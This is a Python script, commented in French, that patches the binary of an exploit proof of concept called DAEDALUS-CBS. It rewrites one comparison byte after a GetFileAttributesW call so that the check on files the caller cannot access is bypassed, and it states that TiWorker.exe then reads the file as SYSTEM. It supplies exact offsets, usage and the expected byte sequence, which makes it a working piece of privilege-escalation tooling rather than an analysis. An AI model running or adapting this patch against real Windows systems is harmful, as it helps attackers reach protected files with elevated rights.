#!/usr/bin/env python3
"""Applique le correctif local au PoC DAEDALUS-CBS pour ignorer le contrôle
GetFileAttributesW effectué avec le token de l'appelant.

Le binaire fourni par le dépôt public contient, dans wmain :

    140002625  call [GetFileAttributesW]
    14000262b  83 f8 ff        cmp eax, 0xffffffff
    14000262e  0f 85 ...       jne  <suite normale>

En remplaçant l'immédiat 0xffffffff par 0, le test devient cmp eax, 0.
GetFileAttributesW renvoie 0xffffffff lorsque le fichier est inaccessible :
la branche jne est alors prise et le contrôle « source does not exist »
est contourné. Le fichier reste lu plus tard par TiWorker.exe en SYSTEM.

Usage :
    python3 patch_daedalus.py daedalus_cbs.exe daedalus_patched.exe
"""
import sys
from pathlib import Path

OFFSET = 0x1A2D  # à vérifier avec objdump si le binaire change


def main():
    if len(sys.argv) != 3:
        print(__doc__, file=sys.stderr)
        raise SystemExit(2)
    src, dst = Path(sys.argv[1]), Path(sys.argv[2])
    data = bytearray(src.read_bytes())
    original = data[OFFSET - 2 : OFFSET + 1]
    if original != bytes.fromhex("83f8ff"):
        raise SystemExit(
            f"séquence inattendue à 0x{OFFSET - 2:x}: {original.hex()} "
            "(vérifier la version du binaire)"
        )
    data[OFFSET] = 0x00
    dst.write_bytes(data)
    print(f"[+] {dst} écrit ({len(data)} octets)")
    print(f"[+] cmp eax, 0xffffffff -> cmp eax, 0 à l'offset 0x{OFFSET:x}")


if __name__ == "__main__":
    main()
